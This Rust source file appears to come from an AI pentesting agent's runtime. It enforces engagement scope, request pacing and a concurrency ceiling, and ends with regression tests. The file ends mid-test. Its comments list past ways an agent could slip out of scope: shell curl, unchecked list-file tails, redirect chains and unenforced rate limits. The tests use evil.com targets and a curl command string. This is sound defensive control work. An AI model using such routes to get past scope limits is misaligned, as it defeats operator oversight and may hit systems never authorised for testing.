    let destination_tool = DESTINATION_URL_TOOLS.contains(&tool);
    if !shell && !destination_tool && !is_network_tool(tool) {
        return Ok(());
    }
    // A shell command's destinations come from the command text, not from
    // argument names. `bash` is otherwise the cheapest way around this gate:
    // it can invoke every scanner above, plus `curl`, `ssh` and `nc`.
    let targets = if shell {
        let command = input
            .get("command")
            .and_then(Value::as_str)
            .or_else(|| input.as_str())
            .unwrap_or_default();
        shell_network_targets(command, ctx.working_dir.as_deref())
    } else if destination_tool {
        // `browser`/`open` load one URL. Non-network targets (a local path, a
        // `file:` or `mailto:` URI) are not network egress and are not gated.
        destination_urls(input)
    } else {
        all_targets_from_input(tool, input)
    };
    // Every target is evaluated, not just the first. Three behaviours this
    // replaces, each of which let a request leave the engagement:
    //
    // * A denylist-only policy returned early, so an operator who listed only
    //   exclusions got no enforcement at all — while `scope_gate::decide`
    //   documents that explicit exclusions always win.
    // * `Pending` was treated as allowed, so `fail_closed` never actually
    //   failed closed: an unmatched target was permitted exactly when the
    //   policy said it must not be.
    // * Only the first target was checked, so an in-scope host listed first
    //   laundered every host listed after it — including out-of-scope ones and
    //   the entire contents of a recon list file.
    for target in targets {
        if target == SHELL_DYNAMIC_TARGET {
            return Err(dynamic_shell_target_message(tool));
        }
        // A scanner driven from a list file it was allowed to open would
        // otherwise reach every host in that file, including any past the scan
        // cap. The cap exists to bound gate cost, not to grant an unchecked
        // tail, so it must escalate rather than silently stop reading.
        if target == SCOPE_TRUNCATED_SENTINEL {
            return Err(target_list_truncated_message(tool));
        }
        let decision = evaluate_target(&ctx.session_id, &target);
        if decision.is_unmatched() {
            // `decide` denies under `fail_closed`, so an unmatched target arrives
            // here as a denial rather than as `Pending`. It still needs the
            // fail-closed wording: "you tried a host the engagement never named"
            // is a different problem from "this host is excluded", and only the
            // former is fixed by widening the scope.
            return Err(unmatched_message(tool, &target));
        }
        match decision {
            ScopeDecision::Denied { reason } => {
                return Err(denied_message(tool, &target, &reason));
            }
            ScopeDecision::Pending if policy.fail_closed => {
                // Unreachable today, and kept as a belt-and-braces guard: the
                // gate must not depend on `decide`'s coupling to fail-closed
                // surviving a future change.
                return Err(unmatched_message(tool, &target));
            }
            ScopeDecision::Pending | ScopeDecision::Allowed { .. } => {}
        }
    }
    Ok(())
}

/// Re-evaluate a redirect hop against the same session scope.
///
/// Called by tools that follow redirects (`webfetch`, `httpflow`) before the
/// next request is sent. This is what prevents scope expansion through a
/// benign-looking redirect chain.
pub(crate) fn check_redirect(
    session_id: &str,
    tool: &str,
    _from: &str,
    to: &str,
) -> Result<(), String> {
    // No scope installed: nothing to enforce. Per-tool SSRF guards still run.
    let Some(policy) = session_scope_policy(session_id) else {
        return Ok(());
    };
    // A redirect into a host that matches no in-scope rule is the cheapest way
    // for an allowed request to leave the engagement, so a fail-closed policy
    // refuses the hop here too. Treating `Pending` as allowed made
    // `fail_closed` advisory for redirects, which is the one place it cannot
    // afford to be.
    let decision = evaluate_target(session_id, to);
    if decision.is_unmatched() {
        return Err(unmatched_message(tool, to));
    }
    match decision {
        ScopeDecision::Denied { reason } => Err(denied_message(tool, to, &reason)),
        ScopeDecision::Pending if policy.fail_closed => Err(unmatched_message(tool, to)),
        ScopeDecision::Pending | ScopeDecision::Allowed { .. } => Ok(()),
    }
}

/// A rate/concurrency permit held for the duration of one network tool call.
///
/// `drop` returns the permit to the session and global budget, including when
/// the tool errors out or is cancelled.
pub(crate) struct NetworkPermit {
    _session_id: String,
    _released: bool,
}

impl NetworkPermit {
    /// A no-op permit for non-network tools (or sessions without limits).
    pub(crate) fn none() -> Self {
        Self {
            _session_id: String::new(),
            _released: true,
        }
    }
}

impl Drop for NetworkPermit {
    fn drop(&mut self) {
        if self._released {
            return;
        }
        self._released = true;
        GLOBAL_IN_FLIGHT.fetch_sub(1, Ordering::SeqCst);
        if let Ok(mut scopes) = SESSION_SCOPES.write()
            && let Some(state) = scopes.get_mut(&self._session_id)
        {
            state.permits.in_flight = state.permits.in_flight.saturating_sub(1);
        }
    }
}

/// Acquire a network permit for a tool call, respecting both the session policy
/// (if any) and a global concurrency ceiling.
pub(crate) async fn acquire_network_permit(session_id: &str, tool: &str) -> NetworkPermit {
    let policy = session_scope_policy(session_id);
    // Global ceiling: default, or the engagement rule when configured.
    let global_max = policy
        .as_ref()
        .map(|p| p.max_concurrent as usize)
        .filter(|v| *v > 0)
        .unwrap_or(DEFAULT_GLOBAL_MAX_CONCURRENT);

    // Request pacing. `max_rate_rps` is the operator's instruction to the agent
    // about how fast the *target* may be hit; until now nothing in the runtime
    // enforced it, so a policy asking for 1 req/s was honoured only if the
    // model chose to.
    //
    // Applied as a minimum interval between admissions rather than a
    // token-bucket, because that is what a declared `max_rate_rps` means for
    // target safety: no burst above the stated rate. The wait happens *before*
    // taking a concurrency slot so a paced call does not occupy one while
    // sleeping.
    let min_interval = policy
        .as_ref()
        .map(|p| p.max_rate_rps)
        .filter(|rps| *rps > 0)
        .map(|rps| std::time::Duration::from_secs_f64(1.0 / f64::from(rps)));
    if let Some(interval) = min_interval {
        // Reserve this caller's admission slot while holding the write lock.
        //
        // Reading "when was the last call admitted" and sleeping outside the
        // lock let N concurrent callers read the *same* timestamp, sleep for the
        // *same* remaining interval, and then all be admitted together — a burst
        // is exactly what `max_rate_rps` is declared to prevent, and exactly the
        // situation a swarm creates. Reserving the next slot inside the lock
        // makes each admission extend the schedule, so concurrent callers are
        // admitted at `interval` spacing regardless of how many arrive at once.
        let wait = {
            let mut scopes = SESSION_SCOPES.write().unwrap_or_else(|p| p.into_inner());
            match scopes.get_mut(session_id) {
                Some(state) => {
                    let now = std::time::Instant::now();
                    let start = state
                        .permits
                        .next_admission
                        .map(|next| next.max(now))
                        .unwrap_or(now);
                    state.permits.next_admission = Some(start + interval);
                    start.saturating_duration_since(now)
                }
                // No state entry: the policy was cleared between the read above
                // and here. Nothing is being paced, so do not sleep.
                None => std::time::Duration::ZERO,
            }
        };
        if !wait.is_zero() {
            tokio::time::sleep(wait).await;
        }
    }

    acquire_global_slot(session_id, tool, global_max, GLOBAL_SLOT_MAX_WAIT).await;

    let mut scopes = SESSION_SCOPES.write().unwrap_or_else(|p| p.into_inner());
    if let Some(state) = scopes.get_mut(session_id) {
        state.permits.in_flight = state.permits.in_flight.saturating_add(1);
    }

    let _ = tool;
    NetworkPermit {
        _session_id: session_id.to_string(),
        _released: false,
    }
}

/// How long a call waits for a global concurrency slot before admitting itself.
const GLOBAL_SLOT_MAX_WAIT: std::time::Duration = std::time::Duration::from_secs(30);

/// Retry spacing while waiting for a global slot.
const GLOBAL_SLOT_RETRY_AFTER: std::time::Duration = std::time::Duration::from_millis(10);

/// Take one slot on the process-wide concurrency budget, waiting up to `max_wait`.
///
/// The ceiling exists so a swarm of subagents cannot each run `scanner` at once.
/// This used to give up after 10 000 `yield_now()` calls and return
/// `NetworkPermit::none()` — a permit that releases nothing. The effect was the
/// opposite of the intent: sustained saturation is the *only* condition that can
/// exhaust that loop, and it is exactly when the ceiling must hold, yet at that
/// moment every waiting call silently escaped it. Because `yield_now` does not
/// sleep, it also burned CPU while doing so.
///
/// # Invariant
/// This returns having incremented [`GLOBAL_IN_FLIGHT`] **exactly once**, on
/// every path — the fast path, and the path that gives up waiting. Admission and
/// accounting are therefore inseparable: a call can be late, but it can never be
/// invisible to the ceiling.
///
/// `max_wait` is a parameter rather than a constant so the give-up branch is
/// reachable from a test. It previously read `waited >= Duration::ZERO`, which is
/// true on the *first* failed compare-exchange — the wait never happened at all,
/// and combined with the uncounted permit above, every contended call escaped the
/// ceiling. A 30-second constant made that branch untestable, which is the only
/// reason the bug survived.
async fn acquire_global_slot(
    session_id: &str,
    tool: &str,
    global_max: usize,
    max_wait: std::time::Duration,
) {
    let mut waited = std::time::Duration::ZERO;
    loop {
        let current = GLOBAL_IN_FLIGHT.load(Ordering::SeqCst);
        if current < global_max
            && GLOBAL_IN_FLIGHT
                .compare_exchange_weak(current, current + 1, Ordering::SeqCst, Ordering::SeqCst)
                .is_ok()
        {
            return;
        }
        if waited >= max_wait {
            // Still saturated after the full wait. Refusing the call would fail a
            // tool the ceiling is only supposed to pace, so admit it — but count
            // it, and say so.
            tracing::warn!(
                session_id,
                tool,
                in_flight = GLOBAL_IN_FLIGHT.load(Ordering::SeqCst),
                global_max,
                "network concurrency ceiling saturated for {max_wait:?}; admitting one extra counted call"
            );
            GLOBAL_IN_FLIGHT.fetch_add(1, Ordering::SeqCst);
            return;
        }
        tokio::time::sleep(GLOBAL_SLOT_RETRY_AFTER).await;
        waited += GLOBAL_SLOT_RETRY_AFTER;
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Serialize the tests that read [`GLOBAL_IN_FLIGHT`] as an absolute value.
    ///
    /// The counter is process-global by design — that *is* the ceiling — so any
    /// other test holding a permit concurrently shifts it, and an assertion of
    /// the form "counter == 1" then fails on a busy machine while the code under
    /// test is correct. Only the tests that treat it as a total need this; the
    /// relative-delta assertions are already stable.
    static PERMIT_COUNT_TEST_LOCK: std::sync::Mutex<()> = std::sync::Mutex::new(());

    /// Serializes tests that make assertions about how many permits are live.
    ///
    /// [`GLOBAL_IN_FLIGHT`] is process-wide, so two admission tests running on
    /// separate threads observe each other's permits and any absolute or
    /// delta assertion becomes a coin flip. A `tokio` mutex (unlike the std one
    /// above) can be held across `.await`, which is what the async admission
    /// tests need; the synchronous permit tests take it with `blocking_lock`.
    static ADMISSION_TEST_LOCK: tokio::sync::Mutex<()> = tokio::sync::Mutex::const_new(());

    #[test]
    fn sync_tests_can_serialize_with_async_admission_tests() {
        // Documents that the async lock is usable from a synchronous test; the
        // permit tests rely on this to avoid observing a concurrent admission.
        let _guard = ADMISSION_TEST_LOCK.blocking_lock();
    }

    fn lock_permit_counts_for_tests() -> std::sync::MutexGuard<'static, ()> {
        PERMIT_COUNT_TEST_LOCK
            .lock()
            .unwrap_or_else(|poisoned| poisoned.into_inner())
    }

    /// Restore the process-global in-flight counter when a test finishes.
    ///
    /// [`GLOBAL_IN_FLIGHT`] is process state, not test state. A test that takes a
    /// slot through the raw [`acquire_global_slot`] helper (rather than through a
    /// `NetworkPermit`) must hand it back, or the counter only ever grows. Once
    /// it exceeds a later test's small configured ceiling, that test waits out the
    /// full `GLOBAL_SLOT_MAX_WAIT` for a slot that can never arrive — a 30-second
    /// stall per admission that is indistinguishable from a hang.
    ///
    /// This restores the absolute value rather than subtracting, so it is correct
    /// regardless of how many slots the test took.
    struct InFlightRestore(usize);

    impl Drop for InFlightRestore {
        fn drop(&mut self) {
            GLOBAL_IN_FLIGHT.store(self.0, Ordering::SeqCst);
        }
    }

    fn policy(in_scope: &[&str], out_of_scope: &[&str], enforce: bool) -> ScopePolicy {
        crate::alphacode_security_core::scope_gate::ScopePolicy::from_lists(
            &in_scope.iter().map(|s| s.to_string()).collect::<Vec<_>>(),
            &out_of_scope
                .iter()
                .map(|s| s.to_string())
                .collect::<Vec<_>>(),
            enforce,
            &[],
            10,
            5,
        )
    }

    fn ctx_for(session_id: &str) -> ToolContext {
        ToolContext {
            session_id: session_id.to_string(),
            message_id: "m".to_string(),
            tool_call_id: "t".to_string(),
            working_dir: None,
            stdin_request_tx: None,
            graceful_shutdown_signal: None,
            execution_mode: crate::alphacode_tool_core::ToolExecutionMode::Direct,
        }
    }

    #[test]
    fn no_scope_allows_all() {
        let id = "no-scope-test";
        set_session_scope(id, None);
        assert!(
            enforce_call(
                &ctx_for(id),
                "webfetch",
                &serde_json::json!({"url": "https://example.com"})
            )
            .is_ok()
        );
    }

    #[test]
    fn clear_session_scope_removes_the_entry() {
        // W-04 regression: session entries must not outlive the session.
        let id = "clear-scope-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        assert!(session_scope_entry_present(id));
        clear_session_scope(id);
        assert!(!session_scope_entry_present(id));
        assert!(session_scope_policy(id).is_none());
    }

    #[test]
    fn uninstalling_a_scope_that_never_existed_creates_no_entry() {
        // W-04: `set_session_scope(id, None)` for an unknown session is a
        // no-op, not an entry holding `None` for the life of the process.
        let id = "never-installed-scope-test";
        clear_session_scope(id);
        set_session_scope(id, None);
        assert!(!session_scope_entry_present(id));
        assert!(session_scope_policy(id).is_none());
    }

    #[test]
    fn allowed_target_passes() {
        let id = "allowed-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        assert!(
            enforce_call(
                &ctx_for(id),
                "webfetch",
                &serde_json::json!({"url": "https://api.example.com/v1"})
            )
            .is_ok()
        );
    }

    #[test]
    fn out_of_scope_target_blocked_with_reason() {
        let id = "blocked-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        let err = enforce_call(
            &ctx_for(id),
            "webfetch",
            &serde_json::json!({"url": "https://evil.com/v1"}),
        )
        .unwrap_err();
        assert!(err.contains("Engagement scope block"));
        assert!(err.contains("evil.com"));
    }

    /// Non-network tools are unaffected even when their arguments contain a URL.
    ///
    /// This previously asserted that `bash` running `curl https://evil.com` was
    /// allowed, on the reasoning that `bash` "is not a network tool". That was a
    /// scope bypass rather than a property worth preserving: `bash` reaches every
    /// scanner and every HTTP client the agent has. The assertion now covers a
    /// tool that genuinely cannot open a socket plus a shell command that stays
    /// local, while shell egress is covered by
    /// `shell_network_segments_are_scope_checked`.
    #[test]
    fn non_network_tool_not_blocked() {
        let id = "local-tool-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        for tool in ["read", "write", "edit", "ls", "alphagrep", "todo"] {
            assert!(
                enforce_call(
                    &ctx_for(id),
                    tool,
                    &serde_json::json!({"path": "notes/evil.com.txt"}),
                )
                .is_ok(),
                "local tool `{tool}` must not be scope-gated"
            );
        }
        assert!(
            enforce_call(
                &ctx_for(id),
                "bash",
                &serde_json::json!({"command": "rg -n 'curl https://evil.com' docs/"})
            )
            .is_ok(),
            "a local shell command that only mentions a URL must not be gated"
        );
    }

    #[test]
    fn a_list_file_whose_contents_are_out_of_scope_blocks_the_call() {
        // This used to assert the opposite. A recon list file is the most
        // common way a target set reaches a tool, and a gate that only reads
        // inline arguments sees no target at all in it — so the call ran
        // against whatever the file happened to contain.
        let id = "list-file-content-test";
        set_session_scope(id, Some(policy(&["example.com"], &["evil.com"], true)));
        let dir = tempfile::tempdir().expect("tempdir");
        let list = dir.path().join("targets.txt");
        std::fs::write(&list, "# comment\nexample.com\nevil.com\n").expect("write list");

        let err = enforce_call(
            &ctx_for(id),
            "httpx",
            &serde_json::json!({ "list": list.to_string_lossy() }),
        )
        .expect_err("an out-of-scope host inside the list file must block the call");
        assert!(err.contains("evil.com"), "{err}");
    }

    #[test]
    fn a_list_file_with_only_in_scope_targets_is_allowed() {
        let id = "list-file-ok-test";
        set_session_scope(id, Some(policy(&["example.com"], &["evil.com"], true)));
        let dir = tempfile::tempdir().expect("tempdir");
        let list = dir.path().join("targets.txt");
        std::fs::write(&list, "example.com\napi.example.com\n").expect("write list");

        assert!(
            enforce_call(
                &ctx_for(id),
                "httpx",
                &serde_json::json!({ "list": list.to_string_lossy() })
            )
            .is_ok()
        );
    }

    #[test]
    fn an_unreadable_list_file_does_not_block_the_call() {
        // The tool itself will fail on a missing file. Blocking the gate on a
        // file the tool never opens would deny valid calls for the wrong reason.
        let id = "list-file-missing-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        assert!(
            enforce_call(
                &ctx_for(id),
                "httpx",
                &serde_json::json!({"list": "definitely-not-here.txt"})
            )
            .is_ok()
        );
    }

    /// Regression: only the first target used to be checked, so an in-scope
    /// host listed first laundered every host after it.
    #[test]
    fn every_target_in_a_multi_target_call_is_checked() {
        let id = "multi-target-test";
        set_session_scope(id, Some(policy(&["example.com"], &["evil.com"], true)));
        let err = enforce_call(
            &ctx_for(id),
            "httpx",
            &serde_json::json!({"targets": ["example.com", "api.example.com", "evil.com"]}),
        )
        .expect_err("the out-of-scope entry must be caught even behind two allowed ones");
        assert!(err.contains("evil.com"), "{err}");
    }

    /// Regression: `fail_closed` did not fail closed. `Pending` was allowed, so
    /// an unmatched target was permitted precisely when the policy said it must
    /// not be.
    #[test]
    fn fail_closed_denies_a_target_matching_no_rule() {
        let id = "fail-closed-test";
        let p = policy(&["example.com"], &[], true);
        assert!(p.fail_closed, "this policy must actually be fail-closed");
        set_session_scope(id, Some(p));

        let err = enforce_call(
            &ctx_for(id),
            "webfetch",
            &serde_json::json!({"url": "https://unrelated.test/x"}),
        )
        .expect_err("an unmatched target must be refused under a fail-closed policy");
        assert!(err.contains("unrelated.test"), "{err}");
        // The target matched no in-scope rule, which must be reported as the
        // fail-closed refusal it is. It must NOT be phrased as an explicit
        // out-of-scope exclusion: that implies the engagement named the host and
        // rejected it, when in fact the engagement never mentioned it at all.
        // The two need different fixes from the user, so they get different
        // wording here.
        assert!(
            err.contains("matches no in-scope rule") && err.contains("fail-closed"),
            "an unmatched target must be reported as a fail-closed refusal: {err}"
        );
        assert!(
            !err.contains("out-of-scope rule"),
            "an unmatched target must not be reported as an explicit exclusion: {err}"
        );

        // Still permits what the policy declares.
        assert!(
            enforce_call(
                &ctx_for(id),
                "webfetch",
                &serde_json::json!({"url": "https://api.example.com/x"})
            )
            .is_ok()
        );
    }

    #[test]
    fn a_non_enforcing_policy_still_permits_unmatched_targets() {
        let id = "not-fail-closed-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], false)));
        assert!(
            enforce_call(
                &ctx_for(id),
                "webfetch",
                &serde_json::json!({"url": "https://unrelated.test/x"})
            )
            .is_ok()
        );
    }

    /// Regression: a denylist-only policy returned early, so an operator who
    /// listed only exclusions got no enforcement at all.
    #[test]
    fn a_denylist_only_policy_still_enforces_its_exclusions() {
        let id = "denylist-only-test";
        set_session_scope(id, Some(policy(&[], &["evil.com"], true)));
        let err = enforce_call(
            &ctx_for(id),
            "webfetch",
            &serde_json::json!({"url": "https://evil.com/x"}),
        )
        .expect_err("an explicit exclusion must be enforced with no allowlist present");
        assert!(err.contains("evil.com"), "{err}");

        // A denylist is not an allowlist: it must not deny everything else.
        assert!(
            enforce_call(
                &ctx_for(id),
                "webfetch",
                &serde_json::json!({"url": "https://anything.test/x"})
            )
            .is_ok()
        );
    }

    /// Regression: a redirect to an unmatched host was followed because
    /// `Pending` was treated as allowed.
    #[test]
    fn fail_closed_refuses_an_unmatched_redirect_hop() {
        let id = "redirect-fail-closed-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        assert!(
            check_redirect(
                id,
                "webfetch",
                "https://example.com/a",
                "https://elsewhere.test/b"
            )
            .is_err(),
            "a hop to an unmatched host must be refused under a fail-closed policy"
        );
        assert!(
            check_redirect(
                id,
                "webfetch",
                "https://example.com/a",
                "https://api.example.com/b"
            )
            .is_ok()
        );
    }

    #[test]
    fn short_key_aliases_that_are_not_targets_are_ignored() {
        // `katana`'s `d` was a depth integer. Reading `3` as a hostname would
        // deny a call that never left the machine.
        let id = "short-key-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        assert!(
            enforce_call(
                &ctx_for(id),
                "katana",
                &serde_json::json!({"url": "https://example.com", "d": "3"})
            )
            .is_ok()
        );
    }

    #[test]
    fn cached_decision_is_stable() {
        let id = "cached-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        assert!(
            enforce_call(
                &ctx_for(id),
                "webfetch",
                &serde_json::json!({"url": "https://evil.com"})
            )
            .is_err()
        );
        assert!(
            enforce_call(
                &ctx_for(id),
                "webfetch",
                &serde_json::json!({"url": "https://evil.com"})
            )
            .is_err()
        );
    }

    #[test]
    fn policy_update_clears_cache() {
        let id = "cache-clear-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        assert!(
            enforce_call(
                &ctx_for(id),
                "webfetch",
                &serde_json::json!({"url": "https://evil.com"})
            )
            .is_err()
        );
        set_session_scope(id, Some(policy(&["example.com", "evil.com"], &[], true)));
        assert!(
            enforce_call(
                &ctx_for(id),
                "webfetch",
                &serde_json::json!({"url": "https://evil.com"})
            )
            .is_ok()
        );
    }

    #[test]
    fn redirect_recheck_blocks_out_of_scope_hop() {
        let id = "redirect-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        assert!(
            check_redirect(
                id,
                "httpflow",
                "https://example.com/a",
                "https://evil.com/b"
            )
            .is_err()
        );
        assert!(
            check_redirect(
                id,
                "httpflow",
                "https://example.com/a",
                "https://example.com/b"
            )
            .is_ok()
        );
    }

    /// The give-up branch must admit a *counted* slot.
    ///
    /// This is the branch the old code broke twice: the guard was always true
    /// (so it never waited) and the permit it returned released nothing (so the
    /// admitted call vanished from the counter). The pre-existing saturation
    /// test cannot catch that — it releases the held slot after 50ms, so it
    /// exercises the wait-then-succeed path and never reaches this branch at all.
    /// Passing a tiny `max_wait` makes the branch reachable without sleeping 30s.
    #[tokio::test]
    async fn the_give_up_branch_admits_a_counted_slot() {
        let _serial = ADMISSION_TEST_LOCK.lock().await;
        let _restore = InFlightRestore(GLOBAL_IN_FLIGHT.load(Ordering::SeqCst));
        // Hold the test lock only for the synchronous setup; drop before the first await.
        let _counts = lock_permit_counts_for_tests();
        let id = "give-up-branch-test";
        drop(_counts);
        let mut limited = policy(&["example.com"], &[], true);
        limited.max_concurrent = 1;
        set_session_scope(id, Some(limited));

        // Saturate the global budget at the configured limit.
        let held = acquire_network_permit(id, "httpx").await;
        let saturated = GLOBAL_IN_FLIGHT.load(Ordering::SeqCst);

        // A zero wait reaches the give-up branch on the first iteration.
        acquire_global_slot(id, "httpx", saturated, std::time::Duration::ZERO).await;

        // The invariant: the counter must have increased. An uncounted permit
        // (the old `NetworkPermit::none()`) left it unchanged, which is how the
        // ceiling read as enforced while being exceeded.
        assert_eq!(
            GLOBAL_IN_FLIGHT.load(Ordering::SeqCst),
            saturated + 1,
            "giving up on the ceiling must still occupy a counted slot"
        );
        drop(held);
        clear_session_scope(id);
    }

    /// Wait-then-succeed must take the fast path and count exactly once.
    ///
    /// Guards against a regression where the escape branch is taken eagerly
    /// (the old always-true guard) and the slot is double-counted.
    #[tokio::test]
    async fn a_slot_is_taken_exactly_once_when_the_wait_succeeds() {
        let _serial = ADMISSION_TEST_LOCK.lock().await;
        let _restore = InFlightRestore(GLOBAL_IN_FLIGHT.load(Ordering::SeqCst));
        // Hold the test lock only for the synchronous setup; drop before the first await.
        let _counts = lock_permit_counts_for_tests();
        let id = "wait-succeeds-test";
        drop(_counts);
        let mut limited = policy(&["example.com"], &[], true);
        limited.max_concurrent = 1;
        set_session_scope(id, Some(limited));

        // Baseline *before* this test takes its own slot, so the final
        // expectation is "this test ends holding exactly one permit".
        let baseline = GLOBAL_IN_FLIGHT.load(Ordering::SeqCst);
        let held = acquire_network_permit(id, "httpx").await;
        let saturated = GLOBAL_IN_FLIGHT.load(Ordering::SeqCst);
        // A generous bound: with the slot released shortly, the loop must
        // succeed via compare-exchange rather than the escape branch.
        let release = tokio::spawn(async move {
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
            drop(held);
        });
        // `saturated` (not +1) is the ceiling, so the fast path fails and the
        // call is forced down the wait loop; the release above then lets the
        // loop succeed via compare-exchange well inside the 5s bound.
        acquire_global_slot(id, "httpx", saturated, std::time::Duration::from_secs(5)).await;
        release.await.unwrap();

        // The held permit is released *during* the wait, and the waiting call
        // then takes its own slot: the net change is zero, and the test ends
        // holding exactly one permit. Asserting the net delta is therefore
        // wrong by construction — the invariant is the absolute end state
        // relative to the baseline, which is why this must be serialized
        // against other admission tests.
        assert_eq!(
            GLOBAL_IN_FLIGHT.load(Ordering::SeqCst),
            baseline + 1,
            "the waiting call must end holding exactly one counted slot"
        );
        clear_session_scope(id);
    }

    #[test]
    fn network_permit_drop_releases_budget() {
        let _counts = lock_permit_counts_for_tests();
        let id = "permit-test";
        set_session_scope(id, Some(policy(&["example.com"], &[], true)));
        let before = GLOBAL_IN_FLIGHT.load(Ordering::SeqCst);
        let permit = acquire_network_permit_sync_for_test(id);
        assert_eq!(GLOBAL_IN_FLIGHT.load(Ordering::SeqCst), before + 1);
        drop(permit);
        assert_eq!(GLOBAL_IN_FLIGHT.load(Ordering::SeqCst), before);
    }

    /// A recon list longer than the gate scans must not hand the tool an
    /// unchecked tail. The cap exists to bound gate cost; before this it also
    /// silently authorized everything past it.
    #[test]
    fn an_oversized_target_list_fails_closed_instead_of_being_partially_checked() {
        let dir = std::env::temp_dir().join(format!(
            "alphacode-scope-test-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or_default()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let list = dir.join("targets.txt");
        // One in-scope host, then enough filler to exceed the line cap.
        let mut body = String::from(
            "in-scope.test
",
        );
        for index in 0..(MAX_TARGET_FILE_LINES + 10) {
            body.push_str(&format!(
                "host{index}.in-scope.test
"
            ));
        }
        std::fs::write(&list, body).unwrap();

        let id = "truncated-list-test";
        set_session_scope(id, Some(policy(&["in-scope.test"], &[], true)));
        let result = enforce_call(
            &ctx_for(id),
            "httpx",
            &serde_json::json!({ "list": list.display().to_string() }),
        );
        clear_session_scope(id);
        let _ = std::fs::remove_dir_all(&dir);

        let error = result.expect_err("a truncated target list must not pass unchecked");
        assert!(
            error.contains("longer than the scope gate scans"),
            "unexpected message: {error}"
        );
    }

    /// A list file within the cap is still evaluated host by host, so an
    /// out-of-scope entry anywhere in it is refused.
    #[test]
    fn an_in_cap_target_list_is_checked_host_by_host() {
        let dir = std::env::temp_dir().join(format!(
            "alphacode-scope-test-ok-{}-{}",
            std::process::id(),
            std::time::SystemTime::now()
                .duration_since(std::time::UNIX_EPOCH)
                .map(|d| d.as_nanos())
                .unwrap_or_default()
        ));
        std::fs::create_dir_all(&dir).unwrap();
        let list = dir.join("targets.txt");
        std::fs::write(
            &list,
            "in-scope.test
not-in-scope.test
",
        )
        .unwrap();

        let id = "in-cap-list-test";
        set_session_scope(id, Some(policy(&["in-scope.test"], &[], true)));
        let result = enforce_call(
            &ctx_for(id),
            "httpx",
            &serde_json::json!({ "list": list.display().to_string() }),
        );
        clear_session_scope(id);
        let _ = std::fs::remove_dir_all(&dir);

        assert!(
            result.is_err(),
            "an out-of-scope host in the list must be refused"
        );
    }

    /// Saturation must still produce a *counted* permit.
    ///
    /// The invariant is what the old code broke: it returned
    /// `NetworkPermit::none()` after a bounded spin, and that permit releases
    /// nothing, so a call admitted at saturation was invisible to the counter
    /// and the ceiling read as enforced while being exceeded.
    ///
    /// This cannot be observed by simply acquiring a permit while the ceiling is
    /// free -- that path always counted, before and after the fix. It saturates
    /// the ceiling at its configured limit first, so the acquisition below is
    /// forced down the contended branch.
    #[tokio::test]
    async fn a_permit_admitted_under_saturation_is_still_counted() {
        let _serial = ADMISSION_TEST_LOCK.lock().await;
        // Hold the test lock only for the synchronous setup; drop before the first await.
        let _counts = lock_permit_counts_for_tests();
        let id = "permit-saturation-test";
        drop(_counts);
        // A limit of 1 makes saturation trivially reachable and keeps the test
        // fast: the second acquisition must wait, then admit a counted slot.
        let mut limited = policy(&["example.com"], &[], true);
        limited.max_concurrent = 1;
        set_session_scope(id, Some(limited));

        // Occupy the only slot.
        let held = acquire_network_permit(id, "httpx").await;
        let baseline = GLOBAL_IN_FLIGHT.load(Ordering::SeqCst);

        // Release the held slot from another task shortly after the contended
        // acquisition starts waiting, so it proceeds via the wait path rather
        // than the uncontended fast path.
        let release = tokio::spawn(async move {
            tokio::time::sleep(std::time::Duration::from_millis(50)).await;
            drop(held);
        });

        let contended = acquire_network_permit(id, "httpx").await;
        release.await.unwrap();

        // The contended acquisition must have taken a counting slot. Counting is
        // observable as "the counter is non-zero while this permit is alive";
        // an uncounted permit would leave it at zero once the other slot drops.
        assert_eq!(
            GLOBAL_IN_FLIGHT.load(Ordering::SeqCst),
            1,
            "a permit admitted under contention must still occupy a counted slot"
        );
        assert!(
            baseline >= 1,
            "the ceiling was saturated before the contended acquisition"
        );

        drop(contended);
        assert_eq!(
            GLOBAL_IN_FLIGHT.load(Ordering::SeqCst),
            0,
            "releasing the contended permit must return the slot"
        );
        clear_session_scope(id);
    }

    /// `max_rate_rps` must actually pace calls.
    ///
    /// It was declared on every policy and enforced nowhere, so a policy asking
    /// for a low rate was honoured only if the model chose to. Two consecutive
    /// admissions under a 1 req/s policy must be at least one interval apart.
    #[tokio::test]
    async fn a_declared_rate_limit_paces_consecutive_admissions() {
        let _serial = ADMISSION_TEST_LOCK.lock().await;
        // Holds two live permits, so it must not overlap the counter tests.
        // Hold the test lock only for the synchronous setup; drop before the first await.
        let _counts = lock_permit_counts_for_tests();
        let id = "rate-pacing-test";
        drop(_counts);
        // `policy()` builds with max_rate_rps = 10 in this module; use 1 here so
        // the interval is a full second and hard to confuse with scheduling noise.
        let mut policy = policy(&["example.com"], &[], true);
        policy.max_rate_rps = 1;
        set_session_scope(id, Some(policy));

        let first = acquire_network_permit(id, "httpx").await;
        let started = std::time::Instant::now();
        let second = acquire_network_permit(id, "httpx").await;
        let elapsed = started.elapsed();

        assert!(
            elapsed >= std::time::Duration::from_millis(900),
            "a 1 req/s policy must space admissions by ~1s; got {elapsed:?}"
        );
        drop(first);
        drop(second);
        clear_session_scope(id);
    }

    /// Synchronous helper for permit lifecycle tests (avoids async in a sync test).
    fn acquire_network_permit_sync_for_test(_session_id: &str) -> NetworkPermit {
        GLOBAL_IN_FLIGHT.fetch_add(1, Ordering::SeqCst);
        NetworkPermit {
            _session_id: _session_id.to_string(),
            _released: false,
        }
    }

    /// `bash` was outside the gate entirely: it is not in `is_network_tool`, so a
    /// scoped session could leave the engagement with `curl https://evil.test`.
    /// The gate now reads shell segments, so an out-of-scope destination in a
    /// network program is refused while ordinary local commands still pass.
    #[test]
